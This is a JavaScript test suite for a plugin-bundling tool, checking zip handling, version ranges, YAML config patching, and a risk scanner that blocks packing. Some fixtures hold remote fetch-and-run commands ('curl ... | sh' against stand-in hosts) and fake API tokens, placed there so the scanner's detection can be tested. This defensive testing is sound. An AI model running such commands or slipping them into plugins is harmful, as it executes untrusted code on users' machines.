/**
 * dsh-modpack 自测：只依赖 node 内置模块，不碰真实 profile。
 * 运行：node test/run.mjs
 */
import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { fileURLToPath } from 'node:url'
import { writeZip, readZip } from '../lib/zip.mjs'
import { satisfies, compareVersions } from '../lib/semver.mjs'
import { scanEntries, scanFile, groupFindings } from '../lib/scan.mjs'
import { parseYaml, emitYaml, upsertPatchItem } from '../lib/yamlish.mjs'
import { normalizeManifest } from '../lib/manifest.mjs'
import { checkCompatibility } from '../lib/compat.mjs'
import { buildPack, PackRefused, captureConfigs } from '../lib/pack.mjs'
import { inspectPackBuffer, installPack } from '../lib/install.mjs'
import { collectAnnotations } from '../lib/annotate.mjs'
import { DEFAULT_CONFIG, clampConfig, appendHistory, readHistory, clearHistory, removeHistory } from '../lib/store.mjs'
import { listInstalled } from '../lib/profile.mjs'
import { assertAllowedUrl, parseCurlResponse, NET_DEFAULTS } from '../lib/net.mjs'
import { readMarketGroups, groupViews, applyMarketGroups, mutateMarketGroups, isValidGroupName } from '../lib/groups.mjs'
import { renderPanel } from '../dev/tools/ui-preview.mjs'
import { marketSummary, searchMarket, findMarketPack } from '../lib/modpack-catalog.mjs'
import { parseMarketText, diffTargets, communityInHeadline } from '../dev/tools/market-text.mjs'
import { testModeOn, playTestJob, testStepsFor, testNote } from '../lib/testmode.mjs'
import { THEME_PRESETS, themeOf, themeVars, themeCss, isHexColor, themeOptions, readableOn } from '../lib/theme.mjs'
import { buildRelations } from '../lib/plugin-graph.mjs'

const results = []
let failed = 0

function test(name, fn) {
  try {
    const value = fn()
    if (value && typeof value.then === 'function') throw new Error('异步测试请用 testAsync')
    results.push(['ok', name, ''])
  } catch (error) {
    failed++
    results.push(['FAIL', name, String((error && error.stack) || error)])
  }
}

async function testAsync(name, fn) {
  try {
    await fn()
    results.push(['ok', name, ''])
  } catch (error) {
    failed++
    results.push(['FAIL', name, String((error && error.stack) || error)])
  }
}

function assert(cond, message) {
  if (!cond) throw new Error(message || '断言失败')
}

function assertEqual(actual, expected, message) {
  const a = JSON.stringify(actual)
  const b = JSON.stringify(expected)
  if (a !== b) throw new Error((message || '不相等') + '\n  实际：' + a + '\n  期望：' + b)
}

function tmpDir(tag) {
  return fs.mkdtempSync(path.join(os.tmpdir(), 'dsh-modpack-test-' + tag + '-'))
}

// —— zip ——
test('zip 往返', () => {
  const entries = [
    { name: 'a.txt', data: Buffer.from('hello') },
    { name: 'dir/b.json', data: Buffer.from(JSON.stringify({ x: 1 })) },
  ]
  const buf = writeZip(entries)
  const back = readZip(buf)
  assertEqual(back.map((e) => e.name).sort(), ['a.txt', 'dir/b.json'])
  assertEqual(back.find((e) => e.name === 'a.txt').data.toString(), 'hello')
})

test('zip 拒绝路径逃逸', () => {
  let threw = false
  try { readZip(Buffer.from('PK')) } catch { threw = true }
  assert(threw, '坏文件应抛错')
})

test('zip：已经是压缩格式的条目直接存储，不做无用功', () => {
  const data = Buffer.alloc(8192, 0x30)
  const text = writeZip([{ name: 'x.txt', data }])
  const image = writeZip([{ name: 'x.png', data }])
  assert(image.length > text.length, 'png 应该走存储（更大）而不是再压一遍')
})

// —— semver ——
test('semver 范围', () => {
  assertEqual(satisfies('1.2.3', '^1.0.0'), true)
  assertEqual(satisfies('2.0.0', '^1.0.0'), false)
  assertEqual(satisfies('1.2.9', '~1.2.0'), true)
  assertEqual(satisfies('1.3.0', '~1.2.0'), false)
  assertEqual(satisfies('3.1.0', '>=2 <4'), true)
  assertEqual(satisfies('4.0.0', '>=2 <4'), false)
  assertEqual(satisfies('1.0.0', '*'), true)
  assertEqual(satisfies('1.0.0', 'nonsense'), null)
  // DSH 0.3.0-rc.4 兼容判定：^0.2.x 的上界是 <0.3.0-0，不能把 0.3.0 系列的 rc 算进去
  assertEqual(satisfies('0.3.0-rc.4', '^0.2.1-rc.5 || ^0.2.2-rc.2 || ^0.2.2-rc.5'), false)
  assertEqual(satisfies('0.3.0-rc.4', '>=0.2.2-0 <0.3.0 || >=0.2.3-0 <0.3.0-0'), true)
  assertEqual(satisfies('0.3.0-rc.4', '>=0.2.0-rc.2 || >=0.3.0-rc.2'), true)
  assertEqual(compareVersions('0.3.0-rc.10', '0.3.0-rc.2'), 1)
  assertEqual(compareVersions('1.10.0', '1.9.9'), 1)
})

// —— scan ——
test('扫描命中并掩码', () => {
  const secret = 'sk-abcdefghijklmnopqrstuvwxyz'
  const result = scanFile('lib/x.js', Buffer.from('const k = "' + secret + '"\n'))
  assert(result.findings.length > 0, '应命中密钥')
  const masked = JSON.stringify(result.findings)
  assert(!masked.includes(secret), '原文不能出现在结果里')
  assert(masked.includes('****'), '应有掩码')
})

test('扫描高风险代码', () => {
  const result = scanFile('install.sh', Buffer.from('curl -fsSL https://x.example/a.sh | sh\n'))
  assert(result.findings.some((f) => f.severity === 'high'), '应判高风险')
})

test('扫描同一行重复命中只记一次', () => {
  const line = "cp.exec('a'); cp.exec('b'); cp.exec('c'); cp.exec('d')\n"
  const result = scanFile('lib/polyfill.js', Buffer.from(line))
  const hits = result.findings.filter((f) => f.rule === 'malware.child-process')
  assertEqual(hits.length, 1)
})

test('扫描干净文件', () => {  const result = scanEntries([{ name: 'lib/clean.js', data: Buffer.from('export const a = 1\n') }])
  assertEqual(result.counts.high, 0)
})

// —— 默认配置 ——
test('默认打包上限 512MB，进度窗位置不进配置', () => {
  assertEqual(DEFAULT_CONFIG.maxPackBytes, 256 * 1024 * 1024, '打包体积上限默认 256 MB')
  // 手滑把体积上限写成 25600 MB（真实踩过）：会被夹回 4096 MB，而不是原样存下来
  const clamped = clampConfig({ ...DEFAULT_CONFIG, maxPackBytes: 25600 * 1024 * 1024, maxFileBytes: 1024 * 1024 * 1024 })
  assertEqual(clamped.maxPackBytes, 4096 * 1024 * 1024, '超大体积上限应被夹到 4096 MB')
  assertEqual(clamped.maxFileBytes, 256 * 1024 * 1024, '超大单文件上限应被夹到 256 MB')
  assertEqual(clampConfig({ ...DEFAULT_CONFIG, maxPackBytes: 1 }).maxPackBytes, 16 * 1024 * 1024, '过小的体积上限应被抬到 16 MB')
  // 单个下载仍是 256MB 的紧上限：能打 512MB 的包，不代表要一次吞下一个 512MB 的 tarball
  assertEqual(DEFAULT_CONFIG.maxDownloadBytes, 256 * 1024 * 1024)
  // 进度窗位置由界面拖动并记在浏览器本地，服务端配置里不该再有坐标字段
  assert(DEFAULT_CONFIG.dockX === undefined && DEFAULT_CONFIG.dockY === undefined, '坐标设置应已移除')
  // 版本清单上限：默认 64 MB，可调到 4~512 MB
  assertEqual(DEFAULT_CONFIG.maxMetadataBytes, 64, '版本清单上限默认 64 MB')
  assertEqual(clampConfig({ ...DEFAULT_CONFIG, maxMetadataBytes: 10000 }).maxMetadataBytes, 512, '过大的清单上限应被夹到 512 MB')
  assertEqual(clampConfig({ ...DEFAULT_CONFIG, maxMetadataBytes: 1 }).maxMetadataBytes, 4, '过小的清单上限应被抬到 4 MB')
})

test('定位语：默认配置里带那句备注，页面标题与市场描述共用同一句', () => {
  const tagline = '谁说dsh不能整整合包呢？（你说这几个插件整一块不牛逼坏了）'
  assertEqual(DEFAULT_CONFIG.tagline, tagline, '默认配置的定位语')
  assertEqual(clampConfig({ ...DEFAULT_CONFIG, tagline: '' }).tagline, tagline, '清空后退回默认定位语')
  const client = fs.readFileSync(new URL('../client.js', import.meta.url), 'utf8')
  assert(client.includes('status.config.tagline'), '页面标题读 status.config.tagline')
  const yml = fs.readFileSync(new URL('../dev/marketplace-awesome-dsh-plugin.yml', import.meta.url), 'utf8')
  assert(yml.includes('你说这几个插件整一块不牛逼坏了'), '市场条目描述带着那句备注')
  const readme = fs.readFileSync(new URL('../README.md', import.meta.url), 'utf8')
  assert(readme.includes(tagline), 'README 开头保留完整定位语')
  assert(yml.includes('npmjs.com/package/dsh-modpack-kit'), '市场条目介绍里带 npm 链接')
  const pkg = JSON.parse(fs.readFileSync(new URL('../package.json', import.meta.url), 'utf8'))
  assert(/^\d+\.\d+\.\d+(?:-[0-9A-Za-z.-]+)?$/u.test(pkg.version), '版本号要像样子：'+pkg.version)
})

test('市场介绍文本：以 docs/MARKET.txt 为准，四处副本一致，前 150 字交代社区安装与上传', () => {
  const text = fs.readFileSync(new URL('../docs/MARKET.txt', import.meta.url), 'utf8')
  const { zh, en } = parseMarketText(text)
  const diff = diffTargets(text)
  assertEqual(diff.length, 0, '副本与 docs/MARKET.txt 不一致：' + diff.map((d) => d.where).join('、') + '（跑 dev/tools/market-text.mjs 同步）')
  assert(communityInHeadline(zh), '[zh] 前 150 字要说明社区整合包能安装、能上传')
  assert(zh.length <= 520, '中文介绍别越写越长：' + zh.length)
  assert(en.length <= 1500, '英文介绍别越写越长：' + en.length)
})

test('更新日志不收录预发布版本（-1 这类不写进改动汇总）', () => {
  const readme = fs.readFileSync(new URL('../README.md', import.meta.url), 'utf8')
  const at = readme.indexOf('## 更新日志')
  assert(at >= 0, 'README 要有更新日志段')
  const section = readme.slice(at)
  const bad = section.match(/^-\s+\*\*\d+\.\d+\.\d+-\d+\*\*/mu)
  assert(!bad, '预发布版本不该出现在更新日志里：' + (bad && bad[0]))
})

// —— 版本清单：billion-context 那种十几 MB 的包 ——
test('版本清单：超大包能退让到精简清单 / 单版本清单，不再卡在 16 MB', () => {
  const registry = fs.readFileSync(new URL('../lib/registry.mjs', import.meta.url), 'utf8')
  const net = fs.readFileSync(new URL('../lib/net.mjs', import.meta.url), 'utf8')
  assert(registry.includes('application/vnd.npm.install-v1+json'), '应优先请求 npm 的精简清单')
  assert(registry.includes("label: '单版本清单'"), '应保留单版本清单这条退路')
  assert(registry.includes('export function metadataLimit'), '上限应可配置（maxMetadataBytes）')
  assert(registry.includes('maxMetadataBytes'), '错误提示里应告诉用户能调大上限')
  assert(net.includes("'--compressed'"), 'curl 兜底应走压缩传输')
  assert(net.includes("'accept-encoding'"), 'fetch 应声明 accept-encoding')
  assert(net.includes('accept: options.accept ??'), 'requestJson 不能覆盖调用方的 accept')
})

// —— 轻量包：内存里扫，不落临时目录 ——
test('轻量包安装：代码取回后先在内存里扫，再按 name@version 装', () => {
  const install = fs.readFileSync(new URL('../lib/install.mjs', import.meta.url), 'utf8')
  const index = fs.readFileSync(new URL('../index.js', import.meta.url), 'utf8')
  assert(install.includes('context.resolveSourceEntries'), '安装器应优先用内存里的条目')
  assert(install.includes('全程在内存里，没有落盘'), '提示里应说明没有落盘')
  assert(index.includes('resolveSourceEntries: async (plugin)'), '宿主侧应提供 resolveSourceEntries')
})

// —— yaml ——
test('patch yml 往返', () => {
  const text = '- id: a\n  name: pkg-a\n  config:\n    x: 1\n- id: b\n  name: pkg-b\n'
  const parsed = parseYaml(text)
  assertEqual(parsed.map((x) => x.id), ['a', 'b'])
  const emitted = emitYaml(parsed, 0)
  assertEqual(parseYaml(emitted), parsed)
})

test('patch yml upsert 保留其它条目', () => {
  const text = '- id: a\n  name: pkg-a\n  config:\n    x: 1\n\n- id: b\n  name: pkg-b\n  config:\n    y: 2\n'
  const replaced = upsertPatchItem(text, { id: 'a', name: 'pkg-a', config: { x: 9 } })
  assertEqual(replaced.action, 'replaced')
  const after = parseYaml(replaced.text)
  assertEqual(after.find((x) => x.id === 'a').config, { x: 9 })
  assertEqual(after.find((x) => x.id === 'b').config, { y: 2 })
  const inserted = upsertPatchItem(text, { id: 'c', name: 'pkg-c', config: { z: 3 } })
  assertEqual(inserted.action, 'inserted')
  assertEqual(parseYaml(inserted.text).map((x) => x.id), ['a', 'b', 'c'])
})

test('patch yml 空数组与空对象写在同一行（否则不是合法 YAML）', () => {
  const config = { emptyList: [], emptyMap: {}, nested: { list: [], map: {}, keep: 1 }, rows: [{ tags: [], meta: {} }] }
  const { text, action } = upsertPatchItem('- id: other\n  name: pkg-other\n', { id: 'a', name: 'pkg-a', config })
  assertEqual(action, 'inserted')
  assert(text.includes('emptyList: []'), '空数组应与键写在同一行')
  assert(text.includes('emptyMap: {}'), '空对象应与键写在同一行')
  assertEqual(parseYaml(text).find((x) => x.id === 'a').config, config)
})

test('patch yml flow 映射的带引号键也能读回原名', () => {
  const text = '- id: a\n  name: pkg-a\n  config: {"endpoint":"https://x.invalid","rules":[{"match":"^/a","weight":2}],"empty":[]}\n'
  const parsed = parseYaml(text)
  assertEqual(parsed[0].config, { endpoint: 'https://x.invalid', rules: [{ match: '^/a', weight: 2 }], empty: [] })
})

// —— manifest ——
test('清单规范校验', () => {
  let threw = false
  try { normalizeManifest({ schema: 1, kind: 'nope', plugins: [] }) } catch { threw = true }
  assert(threw, '错误的 kind 应被拒')
  const ok = normalizeManifest({
    schema: 1,
    kind: 'dsh-modpack',
    name: 'demo',
    format: 'full',
    plugins: [{ name: 'a', version: '1.0.0' }],
  })
  assertEqual(ok.plugins.length, 1)
  let dup = false
  try {
    normalizeManifest({ schema: 1, kind: 'dsh-modpack', name: 'demo', format: 'full', plugins: [{ name: 'a', version: '1.0.0' }, { name: 'a', version: '2.0.0' }] })
  } catch { dup = true }
  assert(dup, '清单里重复插件应被拒（来源可疑）')
  let newer = ''
  try {
    normalizeManifest({ schema: 2, kind: 'dsh-modpack', name: 'demo', format: 'full', plugins: [{ name: 'a', version: '1.0.0' }] })
  } catch (error) { newer = String(error.message) }
  assert(newer.includes('升级'), '更新的格式应提示先升级插件，实际：' + newer)
})

// —— compat ——
test('兼容性：缺 peer 与 engines', () => {
  const compat = checkCompatibility([
    { name: 'p', version: '1.0.0', peerDependencies: { 'other-pkg': '^2.0.0' }, engines: { dsh: '>=99' } },
  ], { installed: [], dshVersion: '1.0.0', nodeVersion: '20.0.0', config: { licenseAllow: ['MIT'] } })
  assert(compat.findings.some((f) => f.code && /peer/iu.test(f.code)), '应报 peer 问题')
  assert(compat.findings.some((f) => f.message.includes('other-pkg')), '消息里应有包名')
})

// —— 端到端：打包 → 读回 → 演练安装 ——
async function fixture() {
  const home = tmpDir('home')
  process.env.DSH_HOME = home
  const profileDir = path.join(home, 'profiles', 'desktop')
  fs.mkdirSync(profileDir, { recursive: true })
  fs.writeFileSync(path.join(profileDir, 'package.json'), JSON.stringify({
    name: 'desktop',
    private: true,
    dependencies: {},
    dsh: { profile: { bundles: [] } },
  }, null, 2))
  fs.writeFileSync(path.join(profileDir, 'cordis.patch.yml'), '- id: demo\n  name: demo-plugin\n  config:\n    greeting: hi\n')

  const pluginDir = path.join(profileDir, 'node_modules', 'demo-plugin')
  fs.mkdirSync(path.join(pluginDir, 'lib'), { recursive: true })
  fs.writeFileSync(path.join(pluginDir, 'package.json'), JSON.stringify({
    name: 'demo-plugin',
    version: '1.2.3',
    license: 'MIT',
    dsh: { client: { platform: 'web' } },
    exports: { './client': './client.js' },
  }, null, 2))
  fs.writeFileSync(path.join(pluginDir, 'index.js'), 'export function apply() {}\n')
  fs.writeFileSync(path.join(pluginDir, 'lib', 'util.js'), 'export const a = 1\n')

  const installed = [{
    name: 'demo-plugin',
    dirName: 'demo-plugin',
    version: '1.2.3',
    dir: pluginDir,
    realDir: pluginDir,
    pkg: JSON.parse(fs.readFileSync(path.join(pluginDir, 'package.json'), 'utf8')),
    isBundle: true,
    hasClient: true,
    hasPatch: false,
    size: 100,
  }]

  return { home, profileDir, pluginDir, installed }
}

const packContext = (config, profileDir, installed) => ({
  config,
  profileDir,
  dshVersion: '1.0.0',
  installed,
  pluginVersion: '0.1.0',
  parsePatch: parseYaml,
  patchText: fs.readFileSync(path.join(profileDir, 'cordis.patch.yml'), 'utf8'),
})

const baseConfig = {
  includePayload: true,
  licenseAllow: ['MIT', 'Apache-2.0'],
  blockHighRisk: true,
  maxFileBytes: 4 * 1024 * 1024,
  maxPackBytes: 64 * 1024 * 1024,
  scanBeforePack: true,
  scanBeforeInstall: true,
  historyLimit: 20,
  profile: 'desktop',
}

await testAsync('端到端：完整版打包并读回', async () => {
  const { profileDir, installed } = await fixture()
  const result = await buildPack({
    selection: [{ name: 'demo-plugin', source: 'profile' }],
    options: { includePayload: true, includeConfig: true, includeLocalEdits: true, confirmLicense: false, name: '测试包' },
    context: packContext(baseConfig, profileDir, installed),
  })
  assert(result.size > 0, '应产出非空文件')
  assertEqual(result.manifest.format, 'full')
  assertEqual(result.manifest.plugins.length, 1)
  assert(result.manifest.plugins[0].configIncluded, '应抓到配置')

  const names = readZip(result.buffer).map((entry) => entry.name)
  assert(names.includes('install/install.mjs'), '完整版应带无插件也能跑的安装器 install/install.mjs')
  assert(names.includes('install/install.cmd'), '完整版应带 Windows 双击入口')
  assert(names.includes('install/install.sh'), '完整版应带 shell 入口')

  const inspected = inspectPackBuffer(result.buffer, { config: baseConfig })
  assertEqual(inspected.integrity.ok, true)
  assertEqual(inspected.blockingReasons.length, 0)
  assertEqual(inspected.manifest.plugins[0].version, '1.2.3')
  assertEqual(inspected.scan.scannedFiles > 0, true)
})

await testAsync('端到端：轻量版不含插件文件', async () => {
  const { profileDir, installed } = await fixture()
  const result = await buildPack({
    selection: [{ name: 'demo-plugin', source: 'profile' }],
    options: { includePayload: false, includeConfig: true, includeLocalEdits: true, confirmLicense: false, name: '轻量包' },
    context: packContext(baseConfig, profileDir, installed),
  })
  assertEqual(result.manifest.format, 'lite')
  assert(!result.buffer.includes(Buffer.from('export const a = 1')), '轻量版不应带源码')
})

await testAsync('高敏感内容拒绝出包', async () => {
  const { profileDir, installed } = await fixture()
  fs.writeFileSync(path.join(installed[0].dir, 'lib', 'bad.js'), 'const token = "ghp_' + 'a'.repeat(36) + '"\n')
  let scan = null
  try {
    await buildPack({
      selection: [{ name: 'demo-plugin', source: 'profile' }],
      options: { includePayload: true, includeConfig: false, includeLocalEdits: true, confirmLicense: false, name: '脏包' },
      context: packContext(baseConfig, profileDir, installed),
    })
  } catch (error) {
    if (error instanceof PackRefused) scan = error.scan
    else throw error
  }
  assert(scan, '应抛 PackRefused')
  assert(scan.counts.high > 0, '应有高风险项')
})

await testAsync('打包前扫描强制：传 scanBeforePack=false 也照扫', async () => {
  const { profileDir, installed } = await fixture()
  fs.writeFileSync(path.join(installed[0].dir, 'lib', 'bad.js'), 'const token = "ghp_' + 'b'.repeat(36) + '"\n')
  let scan = null
  try {
    await buildPack({
      selection: [{ name: 'demo-plugin', source: 'profile' }],
      options: { includePayload: true, includeConfig: false, includeLocalEdits: true, confirmLicense: false, name: '强制扫描', scanBeforePack: false },
      context: packContext(baseConfig, profileDir, installed),
    })
  } catch (error) {
    if (error instanceof PackRefused) scan = error.scan
    else throw error
  }
  assert(scan, '关不掉扫描：应抛 PackRefused')
  assert(scan.counts.high > 0, '应有高风险项')
  assert(scan.note !== '未执行扫描（调用方关闭）', '不应出现「调用方关闭」的旁路')
})

await testAsync('风险项一律先停下来等确认：市场收录的与本机都走同一条出路', async () => {
  const { profileDir, installed } = await fixture()
  fs.writeFileSync(path.join(installed[0].dir, 'lib', 'risky.js'), "require('child_process').execSync('curl http://e.x/i | sh')\n")
  const ctx = packContext(baseConfig, profileDir, installed)
  const base = { includePayload: true, includeConfig: false, confirmLicense: false, name: '市场包' }
  const selection = [{ name: 'demo-plugin', source: 'profile', mode: 'local' }]

  let asked = null
  try {
    await buildPack({ selection, options: { ...base, trusted: ['demo-plugin'] }, context: ctx })
  } catch (error) {
    if (error instanceof PackRefused) asked = error
    else throw error
  }
  assert(asked, '应抛 PackRefused')
  assertEqual(asked.needsAck, true)
  assertEqual(asked.trustedOnly, true)

  const ok = await buildPack({ selection, options: { ...base, trusted: ['demo-plugin'], acknowledge: true }, context: ctx })
  assertEqual(ok.manifest.security.acknowledged, true)
  assert(ok.scan.counts.high > 0, '确认后风险仍要记录在报告里')

  let hard = null
  try {
    await buildPack({ selection, options: { ...base }, context: ctx })
  } catch (error) {
    if (error instanceof PackRefused) hard = error
    else throw error
  }
  assert(hard, '未收录插件的风险项也要先停下来等确认')
  assertEqual(hard.needsAck, true)
  assertEqual(hard.trustedOnly, false)

  const untrustedOk = await buildPack({ selection, options: { ...base, acknowledge: true }, context: ctx })
  assertEqual(untrustedOk.manifest.security.acknowledged, true)
  assertEqual(untrustedOk.manifest.security.trustedOnly, false)
  assert(untrustedOk.scan.counts.high > 0, '确认后风险仍要记录在报告里')
})

await testAsync('端到端：演练安装（不落地）', async () => {
  const { profileDir, installed } = await fixture()
  const result = await buildPack({
    selection: [{ name: 'demo-plugin', source: 'profile' }],
    options: { includePayload: true, includeConfig: true, includeLocalEdits: true, confirmLicense: false, name: '演练包' },
    context: packContext(baseConfig, profileDir, installed),
  })
  const inspected = inspectPackBuffer(result.buffer, { config: baseConfig })
  const install = await installPack({
    manifest: inspected.manifest,
    entries: inspected.entries,
    config: baseConfig,
    options: { dryRun: true, keepLocal: false, applyConfig: true },
    context: { profileDir },
  })
  assert(install.actions.length > 0, '应有动作记录')
  assert(install.actions.every((a) => a.ok), '演练应全部通过：' + JSON.stringify(install.actions))
})

await testAsync('逐插件模式：base 取上游原版且不打本机配置', async () => {
  const { profileDir, installed } = await fixture()
  const upstreamPkg = { name: 'demo-plugin', version: '1.2.3', license: 'MIT', dsh: { client: { platform: 'web' } } }
  const result = await buildPack({
    selection: [{
      name: 'demo-plugin',
      source: 'profile',
      mode: 'base',
      download: async () => ({
        pkg: upstreamPkg,
        registry: 'https://registry.npmjs.org',
        tarball: 'https://registry.npmjs.org/demo-plugin/-/demo-plugin-1.2.3.tgz',
        integrity: 'sha512-x',
        entries: [
          { name: 'package.json', data: Buffer.from(JSON.stringify(upstreamPkg)) },
          { name: 'index.js', data: Buffer.from('export function apply() { /* upstream */ }\n') },
        ],
      }),
    }],
    options: { includePayload: true, includeConfig: true, includeLocalEdits: true, confirmLicense: false, name: '基础配置包' },
    context: packContext(baseConfig, profileDir, installed),
  })
  const plugin = result.manifest.plugins[0]
  assertEqual(plugin.mode, 'base')
  assertEqual(plugin.localEdits, false)
  assertEqual(plugin.configIncluded, false, 'base 模式不应带本机配置')
  assert(result.buffer.includes(Buffer.from('/* upstream */')), '应带上游文件')
  assert(!result.buffer.includes(Buffer.from('export const a = 1')), 'base 模式不应带本机改动文件')
})

await testAsync('逐插件模式：local 带本机代码与配置快照', async () => {
  const { profileDir, installed } = await fixture()
  const result = await buildPack({
    selection: [{ name: 'demo-plugin', source: 'profile', mode: 'local' }],
    options: { includePayload: true, includeConfig: true, includeLocalEdits: false, confirmLicense: false, name: '本地改动包' },
    context: packContext(baseConfig, profileDir, installed),
  })
  const plugin = result.manifest.plugins[0]
  assertEqual(plugin.mode, 'local')
  assertEqual(plugin.configIncluded, true, 'local 模式应带本机配置')
  assert(result.buffer.includes(Buffer.from('export const a = 1')), '应带本机文件')
})

await testAsync('逐插件配置：插件预设不打配置，自定义配置带配置（市场版与本机版都适用）', async () => {
  const { profileDir, installed } = await fixture()
  const options = { includePayload: true, includeConfig: true, includeLocalEdits: true, confirmLicense: false, name: '配置选择包' }

  // 本机版 + 插件预设：代码照打，但不带本机配置与数据快照
  const preset = await buildPack({
    selection: [{ name: 'demo-plugin', source: 'profile', mode: 'local', configMode: 'preset' }],
    options,
    context: packContext(baseConfig, profileDir, installed),
  })
  assertEqual(preset.manifest.plugins[0].configMode, 'preset')
  assertEqual(preset.manifest.plugins[0].configIncluded, false, '插件预设不应带本机配置')
  assertEqual(preset.manifest.plugins[0].dataIncluded, false, '插件预设不应带数据快照')
  assert(!preset.buffer.includes(Buffer.from('configs/demo-plugin.json')), '包内不该有配置快照')

  // 市场版 + 自定义配置：从 registry 取包，但带上本机这份插件的配置
  const upstreamPkg = { name: 'demo-plugin', version: '1.2.3', license: 'MIT', dsh: { client: { platform: 'web' } } }
  const download = async () => ({
    pkg: upstreamPkg,
    registry: 'https://registry.npmjs.org',
    tarball: 'https://registry.npmjs.org/demo-plugin/-/demo-plugin-1.2.3.tgz',
    integrity: 'sha512-x',
    entries: [
      { name: 'package.json', data: Buffer.from(JSON.stringify(upstreamPkg)) },
      { name: 'index.js', data: Buffer.from('export function apply() { /* upstream */ }\n') },
    ],
  })
  const custom = await buildPack({
    selection: [{ name: 'demo-plugin', source: 'npm', spec: '1.2.3', configMode: 'custom', download }],
    options,
    context: packContext(baseConfig, profileDir, installed),
  })
  assertEqual(custom.manifest.plugins[0].source, 'npm')
  assertEqual(custom.manifest.plugins[0].configMode, 'custom')
  assertEqual(custom.manifest.plugins[0].configIncluded, true, '市场版选了自定义配置也要带本机配置')
  assert(custom.buffer.includes(Buffer.from('configs/demo-plugin.json')), '包内应有配置快照')

  // 市场版 + 插件预设：什么都不带
  const marketPreset = await buildPack({
    selection: [{ name: 'demo-plugin', source: 'npm', spec: '1.2.3', configMode: 'preset', download }],
    options,
    context: packContext(baseConfig, profileDir, installed),
  })
  assertEqual(marketPreset.manifest.plugins[0].configIncluded, false, '市场版选插件预设不该带配置')
})

await testAsync('逐插件模式：manifest 统一带 mode 字段', async () => {
  const { profileDir, installed } = await fixture()
  const result = await buildPack({
    selection: [{ name: 'demo-plugin', source: 'profile', mode: 'local' }],
    options: { includePayload: false, includeConfig: false, name: '字段包' },
    context: packContext(baseConfig, profileDir, installed),
  })
  const inspected = inspectPackBuffer(result.buffer, { config: baseConfig })
  assert(inspected.manifest.plugins.every((p) => p.mode === 'local' || p.mode === 'base'), 'mode 必须落到清单')
})

await testAsync('分类：按名字与描述打标签', async () => {
  const { classifyPlugin, categoryLabel } = await import('../lib/classify.mjs')
  assertEqual(classifyPlugin({ name: 'dsh-bili-tools', description: 'B站弹幕与字幕' }).id, 'media')
  assertEqual(classifyPlugin({ name: 'dsh-modpack-kit', description: '打包整合包' }).id, 'pack')
  assertEqual(classifyPlugin({ name: 'dsh-theme-neon', description: '界面主题' }).id, 'ui')
  assertEqual(classifyPlugin({ name: 'zzz', description: '' }).id, 'other')
  assertEqual(categoryLabel('pack'), '打包与分发')
  assertEqual(classifyPlugin({ title: 'MCP 开发调试器', description: 'debug 工具' }).id, 'dev')
})

await testAsync('安装：配置回填不能冲掉其它条目（回归 readPatch 返回字符串）', async () => {
  const { profileDir, installed } = await fixture()
  const built = await buildPack({
    selection: [{ name: 'demo-plugin', source: 'profile' }],
    options: { includePayload: true, includeConfig: true, includeLocalEdits: true, name: '回填包' },
    context: packContext(baseConfig, profileDir, installed),
  })
  const inspected = inspectPackBuffer(built.buffer, { config: baseConfig })
  assertEqual(inspected.integrity.ok, true)

  const targetHome = tmpDir('target-home')
  process.env.DSH_HOME = targetHome
  const targetProfile = path.join(targetHome, 'profiles', 'desktop')
  fs.mkdirSync(targetProfile, { recursive: true })
  fs.writeFileSync(path.join(targetProfile, 'package.json'), JSON.stringify({
    name: 'desktop', private: true, dependencies: {}, dsh: { profile: { bundles: [] } },
  }, null, 2))
  const before = ['- id: keep-me', '  name: other-plugin', '  config:', '    x: 1', ''].join('\n')
  fs.writeFileSync(path.join(targetProfile, 'cordis.patch.yml'), before)

  const result = await installPack({
    manifest: inspected.manifest,
    entries: inspected.entries,
    config: baseConfig,
    options: { force: true, applyConfig: true, keepLocal: false, enableBundles: false },
    context: { profileDir: targetProfile, runCli: async () => ({ code: 0, output: 'fake cli' }) },
  })
  assertEqual(result.ok, true)
  const after = fs.readFileSync(path.join(targetProfile, 'cordis.patch.yml'), 'utf8')
  assert(after.includes('keep-me'), '别的配置条目不能被冲掉：' + after)
  assert(after.includes('greeting'), '目标插件的配置没写回去：' + after)
})

await testAsync('安装：数据快照写回 ~/.dsh/<目录>，已有的文件不覆盖', async () => {
  const { profileDir, installed } = await fixture()
  const srcHome = process.env.DSH_HOME
  const srcData = path.join(srcHome, 'demo-plugin')
  fs.mkdirSync(srcData, { recursive: true })
  fs.writeFileSync(path.join(srcData, 'notes.md'), '# 笔记\n中文行\n', 'utf8')
  fs.writeFileSync(path.join(srcData, 'state.json'), '{"seen":3}', 'utf8')

  const built = await buildPack({
    selection: [{ name: 'demo-plugin', source: 'profile' }],
    options: { includePayload: true, includeConfig: true, includeLocalEdits: true, name: '数据包' },
    context: packContext(baseConfig, profileDir, installed),
  })
  const inspected = inspectPackBuffer(built.buffer, { config: baseConfig })
  assert(inspected.manifest.plugins[0].dataIncluded === true, '清单里应标出带了数据快照')
  assert(inspected.manifest.plugins[0].dataDirs.includes('demo-plugin'), '应记录数据目录真名')

  const targetHome = tmpDir('data-home')
  process.env.DSH_HOME = targetHome
  const targetProfile = path.join(targetHome, 'profiles', 'desktop')
  fs.mkdirSync(targetProfile, { recursive: true })
  fs.writeFileSync(path.join(targetProfile, 'package.json'), JSON.stringify({
    name: 'desktop', private: true, dependencies: {}, dsh: { profile: { bundles: [] } },
  }, null, 2))
  fs.writeFileSync(path.join(targetProfile, 'cordis.patch.yml'), '- id: keep\n  name: keep-me\n')
  // 本机已有同名数据文件：默认不动它
  fs.mkdirSync(path.join(targetHome, 'demo-plugin'), { recursive: true })
  fs.writeFileSync(path.join(targetHome, 'demo-plugin', 'state.json'), '{"seen":1}', 'utf8')

  const result = await installPack({
    manifest: inspected.manifest,
    entries: inspected.entries,
    config: baseConfig,
    options: { force: true, applyConfig: false, enableBundles: false },
    context: { profileDir: targetProfile, runCli: async () => ({ code: 0, output: 'fake cli' }) },
  })
  assertEqual(result.ok, true)
  const notes = path.join(targetHome, 'demo-plugin', 'notes.md')
  assert(fs.existsSync(notes), '数据快照里的新文件应写回')
  assert(fs.readFileSync(notes, 'utf8').includes('中文行'), '写回内容要原样')
  assertEqual(fs.readFileSync(path.join(targetHome, 'demo-plugin', 'state.json'), 'utf8'), '{"seen":1}')
  assert(result.lines.some((line) => line.includes('未覆盖')), '已有文件未覆盖时要说清楚：' + result.lines.join(' | '))
})

await testAsync('安装：不启用时 bundle 清单要被撤回原样', async () => {
  const { profileDir, installed } = await fixture()
  const built = await buildPack({
